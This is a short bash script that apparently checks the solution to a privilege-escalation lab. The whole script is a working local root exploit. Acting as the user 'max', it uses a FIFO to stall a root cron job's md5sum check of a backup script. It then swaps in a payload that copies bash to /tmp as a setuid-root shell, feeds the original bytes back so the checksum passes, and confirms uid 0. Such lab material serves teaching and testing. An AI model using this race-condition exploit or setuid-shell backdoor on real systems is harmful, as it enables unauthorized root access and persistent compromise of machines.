#!/bin/bash
set -euo pipefail

target=/usr/local/share/race-scripts/offsite-backup.sh
fifo=/usr/local/share/race-scripts/race-ci-pipe
payload=/tmp/race-root-check

rm -f "$target" "$fifo" "$payload"
runuser -u max -- mkfifo "$target"

found=0
for _ in $(seq 1 90); do
    if pgrep -f '^/usr/bin/md5sum /usr/local/share/race-scripts/offsite-backup.sh$' >/dev/null; then
        found=1
        break
    fi
    sleep 1
done
if [ "$found" -ne 1 ]; then
    echo "root cron did not block on FIFO within 90 seconds" >&2
    exit 1
fi

runuser -u max -- mv "$target" "$fifo"
runuser -u max -- bash -c "printf '%s\\n' '#!/bin/bash' 'cp /bin/bash /tmp/race-root-check' 'chmod 4755 /tmp/race-root-check' > '$target'; chmod 0755 '$target'"
runuser -u max -- bash -c "cat /usr/local/share/race-scripts/backup/offsite-backup.sh > '$fifo'"

for _ in $(seq 1 15); do
    if [ -u "$payload" ]; then
        break
    fi
    sleep 1
done
if [ ! -u "$payload" ]; then
    echo "TOCTOU payload did not execute as root" >&2
    exit 1
fi

uid=$("$payload" -p -c 'id -u')
test "$uid" = "0"
echo "PASS: max used FIFO to win MD5-check/execute TOCTOU and obtain root"
